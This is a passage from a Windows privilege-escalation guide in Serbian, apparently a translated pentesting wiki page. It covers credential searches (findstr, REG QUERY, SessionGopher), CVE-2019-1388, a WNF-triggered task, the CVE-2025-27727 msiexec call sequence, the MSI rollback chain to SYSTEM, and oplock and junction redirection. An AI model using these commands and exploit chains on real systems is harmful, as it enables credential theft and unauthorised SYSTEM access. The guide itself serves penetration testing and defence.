За Firefox, [Mozilla наводи](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) да су `key4.db` и `logins.json` у профилу упарене датотеке кључа и шифрованих пријава. Њихово присуство само је назнака: проверите да ли су обе датотеке читљиве, да ли постоје сачувани уноси и да ли примарна лозинка штити кључ пре него што закључите да су акредитиви употребљиви. Ако опорављени акредитив припада доменском налогу, засебно проверите ефективна права тог налога за управљање групама и [права групе за читање или дешифровање LAPS лозинке](../active-directory-methodology/laps.md); артефакти прегледача сами по себи не потврђују пут до администраторског приступа.

Алати за издвајање лозинки из прегледача:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Prepisivanje COM DLL-ova**

**Component Object Model (COM)** je tehnologija ugrađena u operativni sistem Windows koja omogućava **međusobnu komunikaciju** između softverskih komponenti napisanih na različitim jezicima. Svaka COM komponenta je **identifikovana pomoću ID-a klase (CLSID)** , a svaka komponenta izlaže funkcionalnosti preko jednog ili više interfejsa, identifikovanih pomoću ID-jeva interfejsa (IID).

COM klase i interfejsi definisani su u registru pod ključevima **HKEY\CLASSES\ROOT\CLSID** odnosno **HKEY\CLASSES\ROOT\Interface** . Ovaj registar se kreira spajanjem **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Unutar CLSID-ova ovog registra nalazi se podključ **InProcServer32** , koji sadrži **podrazumevanu vrednost** koja upućuje na **DLL** i vrednost pod nazivom **ThreadingModel** , koja može biti **Apartment** (jedna nit), **Free** (više niti), **Both** (jedna ili više niti) ili **Neutral** (nezavisno od niti).

![Istorija pregledača – prepisivanje COM DLL-ova: Unutar CLSID-ova ovog registra nalazi se podključ InProcServer32, koji sadrži podrazumevanu vrednost koja upućuje na DLL i vrednost...](<../../images/image (729).png>)

Ukratko, ako možete da **prepišete bilo koju DLL datoteku** koja će se izvršavati, mogli biste da **povećate privilegije** ako tu DLL datoteku izvršava drugi korisnik.

Da biste saznali kako napadači koriste COM otmicu kao mehanizam za održavanje prisustva, pogledajte:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Pretraga generičkih lozinki u datotekama i registru**

**Pretraga sadržaja datoteka**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Pretraga datoteke prema nazivu**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Pretraga naziva ključeva i lozinki u registru**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Alatke za pronalaženje lozinki

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **je msf** dodatak koji sam napravio da bi **automatski pokrenuo svaki POST modul Metasploit-a koji traži akreditive** na žrtvinom sistemu.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) automatski pretražuje sve datoteke koje sadrže lozinke navedene na ovoj stranici.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) je još jedna odlična alatka za izvlačenje lozinki iz sistema.

Alatka [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) pretražuje **sesije**, **korisnička imena** i **lozinke** za različite alatke koje čuvaju ove podatke u čistom tekstu (PuTTY, WinSCP, FileZilla, SuperPuTTY i RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Procureli rukovaoci

Zamislite da **proces koji se izvršava kao SYSTEM otvara novi proces** (`OpenProcess()`) sa **potpunim pristupom**. Isti proces **takođe kreira novi proces** (`CreateProcess()`) **sa niskim privilegijama, ali nasleđuje sve otvorene ručke glavnog procesa**.\
Zatim, ako imate **potpun pristup procesu sa niskim privilegijama**, možete da preuzmete **otvorenu ručku do kreiranog procesa sa visokim privilegijama** pomoću `OpenProcess()` i **ubacite šel-kod**.\
[Pročitajte ovaj primer za više informacija o tome **kako da otkrijete i iskoristite ovu ranjivost**.](leaked-handle-exploitation.md)\
[Pročitajte ovaj **drugi tekst za potpunije objašnjenje kako da testirate i zloupotrebite dodatne otvorene ručke procesa i niti nasleđene sa različitim nivoima dozvola (ne samo potpunim pristupom)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Imitiranje klijenta imenovanog kanala

Segmenti deljene memorije, poznati kao **kanali**, omogućavaju komunikaciju između procesa i prenos podataka.

Windows nudi funkciju pod nazivom **imenovani kanali**, koja omogućava nepovezanim procesima da dele podatke, čak i preko različitih mreža. To podseća na arhitekturu klijent/server, sa ulogama definisanim kao **server imenovanog kanala** i **klijent imenovanog kanala**.

Kada **klijent** pošalje podatke kroz kanal, **server** koji je uspostavio kanal može da **preuzme identitet** **klijenta**, pod uslovom da ima potrebna prava **SeImpersonate** . Identifikovanje **procesa sa visokim privilegijama** koji komunicira preko kanala koji možete da oponašate pruža priliku da **dobijete više privilegije** preuzimanjem identiteta tog procesa kada stupi u interakciju sa kanalom koji ste uspostavili. Uputstva za izvođenje takvog napada možete pronaći [**ovde**](named-pipe-client-impersonation.md) i [**ovde**](#from-high-integrity-to-system).

Takođe, sledeći alat omogućava da **presretnete komunikaciju imenovanog kanala pomoću alata kao što je Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **i ovaj alat omogućava da izlistate i pregledate sve kanale kako biste pronašli načine za eskalaciju privilegija** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Udaljeni upis DWORD vrednosti preko Telephony tapsrv-a do izvršavanja koda

Telephony servis (TapiSrv) u režimu servera izlaže `\\pipe\\tapsrv` (MS-TRP). Udaljeni autentifikovani klijent može da zloupotrebi asinhroni put događaja zasnovan na mailslot-u i pretvori `ClientAttach` u proizvoljan **upis od 4 bajta** u bilo koju postojeću datoteku u koju `NETWORK SERVICE` može da piše, a zatim dobije administratorska prava za Telephony i učita proizvoljnu DLL biblioteku kao servis. Ceo postupak:

- `ClientAttach` sa parametrom `pszDomainUser` podešenim na postojeću putanju u koju može da se piše → servis je otvara pomoću `CreateFileW(..., OPEN_EXISTING)` i koristi je za asinhrone upise događaja.
- Svaki događaj upisuje vrednost `InitContext`, kojom napadač može da upravlja, iz funkcije `Initialize` u tu ručku. Registrujte linijsku aplikaciju pomoću `LRegisterRequestRecipient` (`Req_Func 61`), pokrenite `TRequestMakeCall` (`Req_Func 121`), preuzmite događaje pomoću `GetAsyncEvents` (`Req_Func 0`), a zatim je odjavite/isključite da biste ponovili determinističke upise.
- Dodajte sebe u `[TapiAdministrators]` u datoteci `C:\Windows\TAPI\tsec.ini`, ponovo se povežite, a zatim pozovite `GetUIDllName` sa proizvoljnom putanjom DLL biblioteke da biste izvršili `TSPI_providerUIIdentify` kao `NETWORK SERVICE`.

Više detalja:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Ostalo

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Ekstenzije datoteka koje mogu da pokrenu sadržaj u Windowsu

Pogledajte stranicu **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Zloupotreba rukovalaca protokolima / ShellExecute preko Markdown prikazivača

Klikabilni Markdown linkovi prosleđeni funkciji `ShellExecuteExW` mogu pokrenuti opasne URI rukovaoce (`file:`, `ms-appinstaller:` ili bilo koju registrovanu šemu) i izvršiti datoteke pod kontrolom napadača kao trenutni korisnik. Pogledajte:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Praćenje komandnih linija radi otkrivanja lozinki**

Kada dobijete shell kao korisnik, mogu postojati zakazani zadaci ili drugi procesi koji se izvršavaju i **prosleđuju akreditive u komandnoj liniji**. Skripta u nastavku beleži komandne linije procesa svake dve sekunde i upoređuje trenutno stanje sa prethodnim, prikazujući sve razlike.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Krađa lozinki iz procesa

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Od korisnika sa niskim privilegijama do NT\AUTHORITY SYSTEM (CVE-2019-1388) / zaobilaženje UAC-a

Ako imate pristup grafičkom interfejsu (preko konzole ili RDP-a) i UAC je omogućen, u nekim verzijama Microsoft Windows-a moguće je pokrenuti terminal ili neki drugi proces kao „NT\AUTHORITY SYSTEM“ iz korisničkog naloga bez privilegija.

Ovo omogućava istovremenu eskalaciju privilegija i zaobilaženje UAC-a pomoću iste ranjivosti. Pored toga, nije potrebno ništa instalirati, a binarnu datoteku koja se koristi tokom procesa potpisao je i izdao Microsoft.

Neki od pogođenih sistema su:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Da biste iskoristili ovu ranjivost, potrebno je da izvršite sledeće korake:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Sve potrebne datoteke i informacije nalaze se u sledećem GitHub repozitorijumu:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Od srednjeg nivoa integriteta administratora do visokog nivoa integriteta / zaobilaženje UAC-a

Pročitajte ovo da biste **saznali više o nivoima integriteta**:


{{#ref}}
integrity-levels.md
{{#endref}}

Zatim **pročitajte ovo da biste saznali više o UAC-u i načinima zaobilaženja UAC-a:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Otpremanje NTFS spojeva direktorijuma u korenski direktorijum koji se poslužuje

Aplikacija može da napravi predvidljiv poddirektorijum za otpremanje, upiše u njega naziv datoteke koji je prosledio pozivalac, a zatim obradi datoteku. Ako korisnik sa niskim privilegijama može da ukloni i zameni taj poddirektorijum NTFS spojem pre upisivanja na strani servera, upis može preko spoja dospeti u direktorijum koji se poslužuje na vebu. Skripta postavljena tamo može da se pokrene pod identitetom veb-usluge ako server izvršava tu vrstu datoteke. Ovo je granica proizvoljnog upisa specifična za aplikaciju; direktorijum za otpremanje sa dozvolom za upis ili postojeći spoj sami po sebi to ne dokazuju.

Proverite tačno formiranje putanje i vremenski raspored u rukovaocu otpremanja, efektivne dozvole korisnika za brisanje i kreiranje poddirektorijuma, efektivne ACL-ove odredišta, da li program za upis prati tačke za ponovno tumačenje i da li veb-server izvršava datoteke na tom odredištu. Zasebno potvrdite identitete procesa programa za upis i veb-servera. Pasivni popis može da prikaže ACL-ove direktorijuma i metapodatke o ponovnom tumačenju, ali ne može da utvrdi ponašanje rukovaoca niti buduću zamenu spojem. Ako se izvršavanje odvija pod servisnim nalogom, proverite **stvarni token procesa** pre razmatranja zasebnog puta za iskorišćavanje privilegija tokena.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Čišćenje privilegovanog zakazanog zadatka pokrenuto preko WNF-a

Zakazani zadatak koji onemogućava ručno pokretanje ipak može da izloži okidač dostupan korisniku bez privilegija. При провери привилегованог задатка извезите његов XML и прегледајте **све** окидаче, као и DACL задатка, налог и радњу. Нарочито, `WnfStateChangeTrigger` наводи стање Windows Notification Facility (WNF); ако то стање, заштићено дозволама, омогућава тренутном кориснику да објави ажурирање, корисник може посредно да покрене задатак под конфигурисаним идентитетом упркос `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

На пример, задатак Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` радио је као SYSTEM, прихватао ажурирања WNF стања `7508BCA32C079E41` од стандардног корисника, а затим проверавао `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` чак и када је Recall био онемогућен.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Да бисте проверили могућност покретања, разрешите `ZwUpdateWnfStateData` из `ntdll.dll`, пошаљите празно ажурирање за осмобајтни назив стања и упоредите повратни статус са подацима о последњем покретању задатка или активношћу у Procmon-у. Следећи скраћени тест користи низ бајтова из примера задатка Recall; замените га бајтовима извезеним за задатак који тестирате.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Претварање рекурзивног чишћења у привилеговано брисање

Корисни механизам није само окидач, већ привилегована рутина за чишћење која прихвата директоријум под контролом нападача. Пратите операцију од набрајања до коначне измене: откривање профила/сесија, подређене ставке изабране џокерима, `SHCreateItemFromParsingName` и `IFileOperation::DeleteItem` снажни су показатељи да ће се раније проверена путања касније рекурзивно обилазити. Ако се потомци не отварају у односу на поуздане ручке директоријума и не проверавају пре брисања, нападач може да промени разрешавање путање између набрајања и употребе.<sup>[[43]](#references)</sup>

Упарите WNF окидач са [oplock-ом, junction-ом и заменом симболичке везе Object Manager-а](#from-folder-contents-delete-to-system-eop) описаним у наставку: oplock паузира програм за чишћење након што изабере легитимну подређену ставку, док се уписиви предак замењује, тако да привилеговано брисање, након наставка, разрешава путању преко `\RPC Control` до заштићене мете. У ланцу напада Recall то је омогућило брисање `C:\Config.Msi` са привилегијама SYSTEM, потребно за документовану технику враћања MSI промена.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Угнежђени потомци заобилазе површне исправке за тачке поновног рашчлањивања

Провера само корена директоријума под контролом нападача и његове непосредне подређене ставке не обезбеђује рекурзивно брисање засновано на путањи. Оставите те проверене објекте легитимним, а замену junction-а/oplock-а преместите у додатну подређену ставку испод њих; `IFileOperation::DeleteItem` ће на крају стићи до непровереног потомка и пратити његову нову мету. CVE-2026-20941 настао је управо због овакве непотпуне исправке: прва закрпа за Recall проверила је `UKP` и директоријум чији је назив био у облику GUID-а, али је задржала стару операцију рекурзивног брисања.<sup>[[43]](#references)</sup>

Безбедан образац подразумева отварање **сваког потомка** у односу на већ поуздану ручку директоријума, добијање и проверу коначно разрешене путање/објекта и примену ознаке за брисање на ту проверену ручку. Немојте проверавати префикс, а затим се враћати рекурзивном брисању заснованом на путањи. Током прегледа закрпе проверите и структуре на стварном месту позива: у овом случају, преглед структуре `OBJECT_ATTRIBUTES` током извршавања у `NtCreateFile` показао је да `RootDirectory` није null и да је назив `{GUID}\\secure_file.lock` релативан, чиме је оповргнут погрешан излаз декомпајлера који је наговештавао постојање другог механизма `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Од произвољног брисања/премештања/преименовања директоријума до EoP-а са привилегијама SYSTEM

Техника описана [**у овом блог посту**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks), са примером експлоатационог кода [**доступним овде**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Napad se u osnovi sastoji od zloupotrebe funkcije vraćanja promena programa Windows Installer kako bi se legitimne datoteke zamenile zlonamernim tokom procesa deinstalacije. Za to napadač mora da napravi **zlonamerni MSI instalacioni program** koji će se koristiti za preuzimanje kontrole nad fasciklom `C:\Config.Msi`, koju će Windows Installer kasnije koristiti za smeštanje datoteka za vraćanje promena tokom deinstalacije drugih MSI paketa, pri čemu bi te datoteke bile izmenjene tako da sadrže zlonamerni sadržaj.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Ubacivanje putanje za čišćenje kroz Windows Installer COM (CVE-2025-27727)

Klijent sa niskim nivoom privilegija može da pristupi usluzi `msiexec.exe` koja radi kao SYSTEM preko COM objekta `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Obrnuti inženjering je utvrdio da su relevantni pozivi `IMsiServer` interfejsa `MsiBeginTransactionW` na pomeraju vtable-a `0xA0`, `SetEEUIDirectoryAndFilter` na `0xC8` i `CleanupTempPackages` na `0x50`. Ovi nazivi i pomeraji utvrđeni su obrnutim inženjeringom i mogu se razlikovati između verzija.<sup>[[41]](#references)</sup>

Za korisnika koji nije administrator, `SetEEUIDirectoryAndFilter` oponaša identitet pozivaoca samo dok otvara navedenu putanju sa opcijama `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` i `FILE_FLAG_OPEN_REPARSE_POINT`. Time se dokazuje da pozivalac može da obriše fasciklu i sprečava praćenje tačke za ponovno raščlanjivanje, ali se **ne** povezuje provereni objekat datoteke sa kasnijim čišćenjem niti dokazuje da ga je napravio Windows Installer.<sup>[[41]](#references)</sup>

Nakon poziva `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` zakazuje putanju kao fasciklu, bez obzira na argument filtera koji je prosledio pozivalac. Usluga upisuje imenovanu vrednost `REG_DWORD` u `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: naziv vrednosti je putanja koju kontroliše pozivalac, a podatak `0x00000002` označava fasciklu. Zatim `CleanupTempPackages(NULL, FALSE)` neposredno pokreće čišćenje. Njен privilegovani radni proces nabraja vrednosti registra i prosleđuje stavke fascikli funkciji za rekurzivno brisanje `FDeleteFolder`, bez provere porekla putanje. Ako uobičajeno uklanjanje ne uspe, kod poziva i `LockdownPath`, briše atribute datoteke i pokušava ponovo.<sup>[[41]](#references)</sup>

Minimalni niz poziva rekonstruisan iz `msi.dll` je:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Korisni primitivni mehanizam je ponovno korišćenje putanje, a ne preusmeravanje pomoću spojnice. Registrujte fasciklu `C:\Config.Msi` koju je napravio napadač, uklonite je i dozvolite programu Windows Installer da kasnije ponovo napravi istu putanju sa zaštićenim podacima za vraćanje promena. Čišćenje veruje zastarelom nazivu `TempPackages` i briše novu fasciklu kao SYSTEM. Time se zaobilaze predviđeno ograničenje koje nameće `FILE_FLAG_OPEN_REPARSE_POINT` i ublažavanje rizika od poverenja u preusmeravanja, jer nije potrebna tačka za ponovno raščlanjivanje.<sup>[[41]](#references)</sup>

Ovaj mehanizam brisanja uklapa se u lanac vraćanja promena u nastavku: sačuvajte zaseban zapis `Installer\Folders`, obrišite zaštićenu fasciklu `C:\Config.Msi`, ponovo je napravite sa NULL DACL-om i zadržite ručicu sa pravom `WRITE_DAC` pre nego što instalacioni program učvrsti DACL. Unapred otvorenom ručicom može se vratiti permisivni DACL pomoću `NtSetSecurityObject`, nakon čega se generisana datoteka `.rbs` može zameniti pre nastavka vraćanja promena.<sup>[[41]](#references)</sup>

Microsoft je ispravio ovaj put tako što je sprečio `CMsiTransaction::SetEEUIDirectoryAndFilter` da pozove `ScheduleFileOrFolderDelete` kada je omogućena nova kontrola funkcije. COM poziv i dalje može da vrati uspeh, ali više ne dodaje putanju koju kontroliše napadač u `TempPackages`. Instalirajte bezbednosna ažuriranja za Windows iz aprila 2025. umesto da uspešan povratni rezultat metode koristite kao proveru da li je zakrpa primenjena.<sup>[[41]](#references)[[42]](#references)</sup>

Sažeta tehnika je sledeća:

1. **Faza 1 – Priprema za preuzimanje (ostavite `C:\Config.Msi` praznim)**

- Korak 1: Instalirajte MSI
    - Napravite `.msi` koji instalira bezopasnu datoteku (npr. `dummy.txt`) u fasciklu u koju je moguće upisivati (`TARGETDIR`).
    - Označite instalacioni program kao **„UAC Compliant“**, tako da ga **korisnik bez administratorskih privilegija** može pokrenuti.
    - Ostavite otvoren **rukovalac** za datoteku nakon instalacije.

- Korak 2: Započnite deinstalaciju
    - Deinstalirajte isti `.msi`.
    - Proces deinstalacije počinje premeštanje datoteka u `C:\Config.Msi` i njihovo preimenovanje u `.rbf` datoteke (rezervne kopije za vraćanje).
    - **Proveravajte otvoreni rukovalac datoteke** pomoću `GetFinalPathNameByHandle` da biste otkrili kada datoteka postane `C:\Config.Msi\<random>.rbf`.

- Korak 3: Prilagođena sinhronizacija
    - `.msi` sadrži **prilagođenu radnju deinstalacije (`SyncOnRbfWritten`)** koja:
        - Signalizira kada je `.rbf` upisana.
        - Zatim **čeka** na drugi događaj pre nego što nastavi deinstalaciju.

- Korak 4: Sprečite brisanje datoteke `.rbf`
    - Kada se signalizira, **otvorite datoteku `.rbf`** bez `FILE_SHARE_DELETE` — to **sprečava njeno brisanje**.
    - Zatim **pošaljite signal nazad** kako bi deinstalacija mogla da se završi.
    - Windows Installer ne uspeva da izbriše datoteku `.rbf` i, pošto ne može da izbriše sav sadržaj, **`C:\Config.Msi` se ne uklanja**.

- Korak 5: Ručno izbrišite datoteku `.rbf`
    - Vi (napadač) ručno brišete datoteku `.rbf`.
    - Sada je **`C:\Config.Msi` prazna** i spremna za preuzimanje.

> U ovom trenutku **aktivirajte ranjivost koja omogućava brisanje proizvoljne fascikle na nivou SYSTEM naloga** da biste izbrisali `C:\Config.Msi`.

2. **Faza 2 – Zamena skripti za vraćanje zlonamernim skriptama**

- Korak 6: Ponovo napravite `C:\Config.Msi` sa slabim ACL dozvolama
    - Ponovo sami napravite fasciklu `C:\Config.Msi`.
    - Postavite **slabe DACL-ove** (npr. Everyone:F) i **zadržite otvoren rukovaoc** sa `WRITE_DAC`.

- Korak 7: Pokrenite drugu instalaciju
    - Ponovo instalirajte `.msi` pomoću:
        - `TARGETDIR`: Lokacija u koju je moguće upisivati.
        - `ERROROUT`: Promenljiva koja izaziva prinudni neuspeh.
    - Ova instalacija će se ponovo koristiti za pokretanje **vraćanja u prethodno stanje** , koje čita `.rbs` i `.rbf`.

- Korak 8: Nadgledajte pojavu datoteke `.rbs`
    - Koristite `ReadDirectoryChangesW` za nadgledanje lokacije `C:\Config.Msi` dok se ne pojavi nova datoteka `.rbs`.
    - Zabeležite njen naziv datoteke.

- Korak 9: Sinhronizacija pre vraćanja u prethodno stanje
    - `.msi` sadrži **prilagođenu radnju instalacije (`SyncBeforeRollback`)** koja:
        - Signalizira događaj kada se kreira datoteka `.rbs`.
        - Zatim **čeka** pre nego što nastavi.

- Korak 10: Ponovo primenite slabe ACL-ove
    - Nakon prijema događaja `.rbs created`:
        - Windows Installer **ponovo primenjuje snažne ACL-ove** na `C:\Config.Msi`.
        - Ali pošto još uvek imate otvoren rukovaoc sa `WRITE_DAC`, možete ponovo **primeniti slabe ACL-ove** .

> ACL-ovi se **proveravaju samo pri otvaranju rukovaoca**, tako da i dalje možete upisivati u fasciklu.

- Korak 11: Postavite lažne datoteke `.rbs` i `.rbf`
    - Zamenite datoteku `.rbs` **lažnom skriptom za vraćanje u prethodno stanje** koja nalaže Windows-u da:
        - Vrati vašu datoteku `.rbf` (zlonamerni DLL) na **privilegovanu lokaciju** (npr. `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Postavite lažnu datoteku `.rbf` koja sadrži **zlonamerni DLL sadržaj na nivou SYSTEM-a**.

- Korak 12: Pokrenite vraćanje u prethodno stanje
    - Signalizirajte događaj sinhronizacije kako bi se instalacioni program nastavio.
    - **Prilagođena radnja tipa 19 (`ErrorOut`)** podešena je da **namerno izazove neuspeh instalacije** u poznatom trenutku.
    - To pokreće **vraćanje promena**.

- Korak 13: SYSTEM instalira vašu DLL biblioteku
    - Windows Installer:
        - Čita vašu zlonamernu datoteku `.rbs`.
        - Kopira vašu DLL biblioteku `.rbf` na ciljnu lokaciju.
    - Sada imate **zlonamernu DLL biblioteku na putanji koju učitava SYSTEM**.

- Završni korak: izvršavanje SYSTEM koda
    - Pokrenite pouzdani **binarni program koji se automatski pokreće sa povišenim privilegijama** (npr. `osk.exe`) i koji učitava DLL biblioteku čije ste učitavanje preusmerili.
    - **Bum**: vaš kod se izvršava **kao SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Od proizvoljnog brisanja/pomeranja/preimenovanja datoteka do EoP-a na SYSTEM nivo

Glavna tehnika vraćanja MSI-ja (prethodna) podrazumeva da možete da izbrišete **celu fasciklu** (npr. `C:\Config.Msi`). Ali šta ako vaša ranjivost omogućava samo **proizvoljno brisanje datoteka** ?

Mogli biste da iskoristite **interne mehanizme NTFS-a**: svaka fascikla ima skriveni alternativni tok podataka pod nazivom:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Ovaj tok čuva **metapodatke indeksa** fascikle.

Dakle, ako **izbrišete tok `::$INDEX_ALLOCATION`** neke fascikle, NTFS **uklanja celu fasciklu** iz sistema datoteka.

To možete da uradite pomoću standardnih API-ja za brisanje datoteka, kao što je:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Iako pozivate API za brisanje *datoteke* , on **briše samu fasciklu**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Od brisanja sadržaja fascikle do EoP-a na SYSTEM nivo
Šta ako vam primitiv ne dozvoljava brisanje proizvoljnih datoteka/fascikli, ali vam **dozvoljava brisanje sadržaja fascikle koju kontroliše napadač**?

1. Korak 1: Pripremite fasciklu i datoteku-mamac
- Napravite: `C:\temp\folder1`
- Unutar nje: `C:\temp\folder1\file1.txt`

2. Korak 2: Postavite **oplock** na `file1.txt`
- Oplock **pauzira izvršavanje** kada privilegovani proces pokuša da izbriše `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. 3\. корак: Покрените SYSTEM процес (нпр. `SilentCleanup`)
- Овај процес скенира фасцикле (нпр. `%TEMP%`) и покушава да избрише њихов садржај.
- Када дође до `file1.txt`, **оплок се активира** и предаје контролу вашем повратном позиву.

4. 4\. корак: Унутар оплок повратног позива – преусмерите брисање

- Опција А: Преместите `file1.txt` на друго место
    - Тиме се празни `folder1` без прекидања оплока.
    - Немојте директно брисати `file1.txt` — то би прерано ослободило оплок.

- Опција Б: Претворите `folder1` у **спојницу**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Опција В: Направите **симболичку везу** у `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Ово циља NTFS интерни ток у ком се чувају метаподаци фасцикле — његовим брисањем брише се фасцикла.

5. 5\. корак: Ослободите оплок
- SYSTEM процес наставља рад и покушава да избрише `file1.txt`.
- Али сада, због спојнице и симболичке везе, заправо брише:
